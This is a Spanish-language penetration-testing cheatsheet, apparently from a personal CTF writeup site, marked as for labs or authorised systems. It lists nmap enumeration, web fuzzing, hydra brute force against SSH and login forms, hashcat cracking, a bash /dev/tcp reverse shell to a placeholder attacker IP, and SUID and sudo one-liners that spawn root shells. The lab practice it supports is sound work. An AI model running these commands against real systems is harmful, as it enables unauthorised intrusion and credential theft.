---
title: Cheatsheet
icon: fas fa-terminal
order: 5
---

Comandos que uso en mis writeups. Solo para laboratorios o sistemas con autorización.

## Enumeración

```bash
ping -c 1 <ip>                                  # TTL ~64 Linux, ~128 Windows
nmap -sVC -p- --min-rate 5000 <ip> -oN nmap.txt
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount <ip>
smbclient //<ip>/anonymous
searchsploit <servicio> <version>
```

## Web

```bash
gobuster dir -u http://<ip> -w /usr/share/wordlists/dirb/common.txt
ffuf -u 'http://<ip>/pagina.php?FUZZ=id' -w <wordlist> -fs <tamaño>
curl -i http://<ip>/
```

## Fuerza bruta

```bash
hydra -l <usuario> -P /usr/share/wordlists/rockyou.txt ssh://<ip>
hydra -l <usuario> -P <wordlist> -s <puerto> <ip> http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials."
hashcat -m 1400 -a 0 hash.txt /usr/share/wordlists/rockyou.txt   # SHA-256
```

## Reverse shell y estabilización

```bash
nc -lvnp 4444
```

```bash
bash -c 'bash -i >& /dev/tcp/<tu_ip>/4444 0>&1'
```

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z
stty raw -echo; fg
```

## Escalada de privilegios

```bash
sudo -l
find / -perm -4000 -type f 2>/dev/null
cat /etc/crontab
```

```bash
# Python con SUID
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
# find con SUID
find . -exec /bin/sh -p \; -quit
# ruby permitido con sudo
sudo ruby -e 'exec "/bin/sh"'
```
